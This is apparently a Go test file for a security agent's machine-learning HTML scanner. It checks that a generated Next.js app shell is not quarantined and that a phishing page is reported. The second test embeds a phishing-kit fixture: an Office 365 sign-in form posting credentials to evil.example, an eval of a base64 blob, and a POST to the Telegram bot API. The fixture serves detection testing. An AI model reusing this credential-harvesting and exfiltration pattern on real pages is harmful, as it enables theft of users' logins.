package mlscan

import (
	"fmt"
	"strings"
	"testing"

	"github.com/siem-platform/agent/internal/mlscore"
)

// A framework's prerendered page (a Next.js app shell: script tags, the
// flight data pushes, no form, no redirect, nothing decoded) scored 0.53-0.59
// on the HTML model, over its 0.1% threshold (0.512), and 140 such pages from
// a developer's build output were quarantined (2026-12-28).
func TestHTMLPageWithNothingItCouldDoIsClean(t *testing.T) {
	page := appShell()
	h, err := mlscore.DefaultHTML()
	if err != nil {
		t.Fatal(err)
	}
	// the fixture must still be one the model alone calls malicious, or the
	// test below proves nothing
	if s, _ := h.ScoreFile(page); s <= h.Thresholds.FPR01 {
		t.Fatalf("fixture scores %.3f, not over the malicious threshold %.3f", s, h.Thresholds.FPR01)
	}
	v, ok := ClassifyAt(nil, nil, page, "/srv/app/.next/server/app/index.html")
	if !ok || v.Kind != "html" || v.Level != "clean" || v.Certain {
		t.Fatalf("app shell: %+v ok=%v", v, ok)
	}
	var p pushed
	c := &Checker{Push: p.push, Mode: func(string, string) string { return ModeBlock },
		Quarantine: func(string) error { t.Fatal("an app shell was quarantined"); return nil }}
	if c.Check("/srv/app/.next/server/app/index.html", "s1", page, "") || len(p.lines) != 0 {
		t.Fatalf("app shell reported: %q", p.lines)
	}
}

// The HTML model has no 0.01% threshold, so its verdict alone never
// quarantines: a phishing page is reported, an analyst decides.
func TestHTMLModelVerdictIsReportedNotQuarantined(t *testing.T) {
	kit := []byte(`<!DOCTYPE html><html><head><title>Microsoft Office 365 - Sign in</title></head><body>
<form action="https://evil.example/next.php" method="post"><input type="email" name="u"><input type="password" name="p"></form>
<script>var d=atob("` + strings.Repeat("QUJD", 400) + `");eval(d);window.location.href="https://x.example/";
$.ajax({type:"POST",url:"https://api.telegram.org/bot1/sendMessage"})</script></body></html>`)
	h, _ := mlscore.DefaultHTML()
	if h.Thresholds.FPR001 > 0 {
		t.Skip("the HTML model now has a 0.01% threshold")
	}
	v, ok := Classify(nil, nil, kit)
	if !ok || v.Level != "malicious" || v.Certain {
		t.Fatalf("kit: %+v ok=%v", v, ok)
	}
	var p pushed
	c := &Checker{Push: p.push, Mode: func(string, string) string { return ModeBlock },
		Quarantine: func(string) error { t.Fatal("quarantined on the HTML model alone"); return nil }}
	c.Check("/home/u/Downloads/invoice.html", "s2", kit, "")
	if len(p.lines) != 1 || !strings.Contains(p.lines[0], "action=detected level=malicious kind=html") {
		t.Fatalf("lines %q", p.lines)
	}
}

// appShell builds a Next.js app shell page in memory: written to disk as
// .html, the agent on a developer's machine quarantines it.
func appShell() []byte {
	seed := uint32(7)
	id := func() string {
		const chars = "abcdefghijklmnopqrstuvwxyz0123456789_"
		b := make([]byte, 13)
		for i := range b {
			seed = seed*1664525 + 1013904223
			b[i] = chars[(seed>>16)%uint32(len(chars))]
		}
		return string(b)
	}
	q := `\"` // a quote inside the flight data's JSON string
	var sb strings.Builder
	sb.WriteString(`<!DOCTYPE html><html lang="en" class="a1_variable b2_variable"><head><meta charSet="utf-8"/>` +
		`<meta name="viewport" content="width=device-width, initial-scale=1"/>`)
	for i := 0; i < 3; i++ {
		fmt.Fprintf(&sb, `<link rel="preload" href="/_next/static/media/%s-s.p.%s.woff2" as="font" crossorigin="" type="font/woff2"/>`, id(), id())
	}
	fmt.Fprintf(&sb, `<link rel="stylesheet" href="/_next/static/chunks/%s.css" data-precedence="next"/>`+
		`<link rel="preload" as="script" fetchPriority="low" href="/_next/static/chunks/%s.js"/>`, id(), id())
	for i := 0; i < 8; i++ {
		fmt.Fprintf(&sb, `<script src="/_next/static/chunks/%s.js" async=""></script>`, id())
	}
	sb.WriteString(`<meta name="next-size-adjust" content=""/><title>Team Console</title><meta name="description" content="Internal dashboard"/>` +
		`<link rel="icon" href="/favicon.ico" sizes="48x48" type="image/x-icon"/>`)
	fmt.Fprintf(&sb, `<script src="/_next/static/chunks/%s.js" noModule=""></script></head>`, id())
	sb.WriteString(`<body class="min-h-screen" style="font-family:system-ui,Segoe UI,Roboto,Apple Color Emoji"><div hidden=""><!--$--><!--/$--></div>` +
		`<div class="grid min-h-screen place-items-center"><span class="inline-flex items-center gap-2"><svg xmlns="http://www.w3.org/2000/svg" ` +
		`width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" class="lucide animate-spin" aria-hidden="true">` +
		`<path d="M21 12a9 9 0 1 1-6.219-8.56"></path></svg> Loading…</span></div><!--$--><!--/$-->`)
	fmt.Fprintf(&sb, `<script id="_R_">(globalThis["TURBOPACK"] || (globalThis["TURBOPACK"] = [])).push({"otherChunks":`+
		`["static/chunks/%s.js","static/chunks/%s.js"],"runtimeModuleIds":[94553]});</script>`, id(), id())
	fmt.Fprintf(&sb, `<script src="/_next/static/chunks/%s.js" async=""></script>`, id())
	sb.WriteString(`<script>(self.__next_f=self.__next_f||[]).push([0])</script>`)
	for i := 0; i < 14; i++ {
		seed = seed*1664525 + 1013904223
		mod := 10000 + seed>>8%90000
		fmt.Fprintf(&sb, `<script>self.__next_f.push([1,"%x:I[%d,[`+q+`static/chunks/%s.js`+q+`,`+q+`static/chunks/%s.js`+q+`],`+q+`default`+q+`]\n`+
			`%x:[[`+q+`$`+q+`,`+q+`meta`+q+`,`+q+`0`+q+`,{`+q+`charSet`+q+`:`+q+`utf-8`+q+`}],[`+q+`$`+q+`,`+q+`link`+q+`,`+q+`1`+q+`,{`+
			q+`rel`+q+`:`+q+`stylesheet`+q+`,`+q+`href`+q+`:`+q+`/_next/static/chunks/%s.css`+q+`,`+q+`precedence`+q+`:`+q+`next`+q+`,`+
			q+`crossOrigin`+q+`:`+q+`$undefined`+q+`,`+q+`nonce`+q+`:`+q+`$undefined`+q+`}]]\n"])</script>`,
			i+1, mod, id(), id(), i+20, id())
	}
	sb.WriteString(`</body></html>`)
	return []byte(sb.String())
}
